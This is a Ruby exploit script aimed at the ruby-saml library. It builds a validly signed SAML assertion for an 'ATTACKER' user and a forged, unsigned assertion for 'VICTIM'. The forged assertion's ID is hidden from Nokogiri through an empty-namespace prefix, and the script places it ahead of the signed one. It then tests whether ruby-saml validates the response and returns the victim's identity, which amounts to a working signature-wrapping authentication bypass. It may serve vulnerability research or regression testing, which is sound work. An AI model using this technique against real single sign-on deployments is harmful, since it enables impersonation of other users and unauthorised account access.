rsver = ARGV[0]; mode = ARGV[1]
gem 'rexml','3.2.6'; gem 'nokogiri','1.16.5'; gem 'ruby-saml', "=#{rsver}"
require 'nokogiri'; require 'openssl'; require 'base64'; require 'onelogin/ruby-saml'
A="urn:oasis:names:tc:SAML:2.0:assertion"; P="urn:oasis:names:tc:SAML:2.0:protocol"
DSIG="http://www.w3.org/2000/09/xmldsig#"; C14N="http://www.w3.org/2001/10/xml-exc-c14n#"
def c14n(n); n.canonicalize(Nokogiri::XML::XML_C14N_EXCLUSIVE_1_0); end
key=OpenSSL::PKey::RSA.new(2048); cert=OpenSSL::X509::Certificate.new
cert.version=2;cert.serial=1;cert.not_before=Time.now-3600;cert.not_after=Time.now+86400
cert.subject=cert.issuer=OpenSSL::X509::Name.parse("/CN=idp.test");cert.public_key=key.public_key
cert.sign(key,OpenSSL::Digest::SHA256.new); certb64=Base64.strict_encode64(cert.to_der)
now=Time.now.utc; nb=(now-300).strftime("%Y-%m-%dT%H:%M:%SZ"); na=(now+300).strftime("%Y-%m-%dT%H:%M:%SZ")
iss="http://idp.test/realm"; GID="ID_GEN"
# GENUINE: element prefix g bound to EMPTY ns, plain ID=X, signed over itself
gbody=%Q{<g:Assertion xmlns:g="" xmlns:saml="#{A}" ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{iss}</saml:Issuer>__SIG__<saml:Subject><saml:NameID>ATTACKER</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}"/></saml:Subject></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></g:Assertion>}
# fix stray tag typo
gbody=gbody.sub('</saml:Subject></saml:Subject>','</saml:SubjectConfirmation></saml:Subject>')
nosig=gbody.sub('__SIG__','')
adoc=Nokogiri::XML(nosig){|c| c.strict}
dig=Base64.strict_encode64(OpenSSL::Digest::SHA256.digest(c14n(adoc.root)))
si=%Q{<ds:SignedInfo xmlns:ds="#{DSIG}"><ds:CanonicalizationMethod Algorithm="#{C14N}"/><ds:SignatureMethod Algorithm="http://www.w3.org/2001/04/xmldsig-more#rsa-sha256"/><ds:Reference URI="##{GID}"><ds:Transforms><ds:Transform Algorithm="http://www.w3.org/2000/09/xmldsig#enveloped-signature"/><ds:Transform Algorithm="#{C14N}"/></ds:Transforms><ds:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256"/><ds:DigestValue>#{dig}</ds:DigestValue></ds:Reference></ds:SignedInfo>}
sic=c14n(Nokogiri::XML(si){|c| c.strict}.root)
sv=Base64.strict_encode64(key.sign(OpenSSL::Digest::SHA256.new,sic))
sig=%Q{<ds:Signature xmlns:ds="#{DSIG}">#{si}<ds:SignatureValue>#{sv}</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>#{certb64}</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature>}
genuine=gbody.sub('__SIG__',sig)
# FORGED: saml:Assertion, ID hidden from noko via empty-prefix e:ID, victim
forged=%Q{<saml:Assertion xmlns:saml="#{A}" xmlns:e="" e:ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{iss}</saml:Issuer><saml:Subject><saml:NameID>VICTIM</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion>}
body = (mode=="attack") ? (forged+genuine) : (nosig_sig=genuine)
# conforming: a single normal saml:Assertion signed (use a normal saml-prefixed genuine)
if mode=="conforming"
  gb2=%Q{<saml:Assertion xmlns:saml="#{A}" ID="#{GID}" Version="2.0" IssueInstant="#{nb}"><saml:Issuer>#{iss}</saml:Issuer>__SIG__<saml:Subject><saml:NameID>ATTACKER</saml:NameID><saml:SubjectConfirmation Method="urn:oasis:names:tc:SAML:2.0:cm:bearer"><saml:SubjectConfirmationData NotOnOrAfter="#{na}"/></saml:SubjectConfirmation></saml:Subject><saml:Conditions NotBefore="#{nb}" NotOnOrAfter="#{na}"/><saml:AuthnStatement AuthnInstant="#{nb}"><saml:AuthnContext><saml:AuthnContextClassRef>urn:oasis:names:tc:SAML:2.0:ac:classes:Password</saml:AuthnContextClassRef></saml:AuthnContext></saml:AuthnStatement></saml:Assertion>}
  ns2=gb2.sub('__SIG__',''); ad2=Nokogiri::XML(ns2){|c| c.strict}
  d2=Base64.strict_encode64(OpenSSL::Digest::SHA256.digest(c14n(ad2.root)))
  si2=si.sub(dig,d2); sic2=c14n(Nokogiri::XML(si2){|c| c.strict}.root)
  sv2=Base64.strict_encode64(key.sign(OpenSSL::Digest::SHA256.new,sic2))
  sig2=%Q{<ds:Signature xmlns:ds="#{DSIG}">#{si2}<ds:SignatureValue>#{sv2}</ds:SignatureValue><ds:KeyInfo><ds:X509Data><ds:X509Certificate>#{certb64}</ds:X509Certificate></ds:X509Data></ds:KeyInfo></ds:Signature>}
  body=gb2.sub('__SIG__',sig2)
end
resp=%Q{<samlp:Response xmlns:samlp="#{P}" xmlns:saml="#{A}" ID="ID_RESP" Version="2.0" IssueInstant="#{nb}" Destination="http://sp.test/acs"><saml:Issuer>#{iss}</saml:Issuer><samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>#{body}</samlp:Response>}
s=OneLogin::RubySaml::Settings.new; s.idp_cert=cert.to_pem; s.assertion_consumer_service_url="http://sp.test/acs"
s.issuer="http://sp.test/metadata"; s.idp_entity_id=iss; s.sp_entity_id="http://sp.test/metadata"
s.security[:want_assertions_signed]=true
r=OneLogin::RubySaml::Response.new(Base64.strict_encode64(resp),{settings:s,skip_recipient_check:true,allowed_clock_drift:600})
v=r.is_valid? rescue "EXC"
puts "rsver=#{rsver} mode=#{mode} is_valid?=#{v} name_id=#{(r.name_id rescue 'ERR')} errors=#{r.errors.inspect[0,180]}"
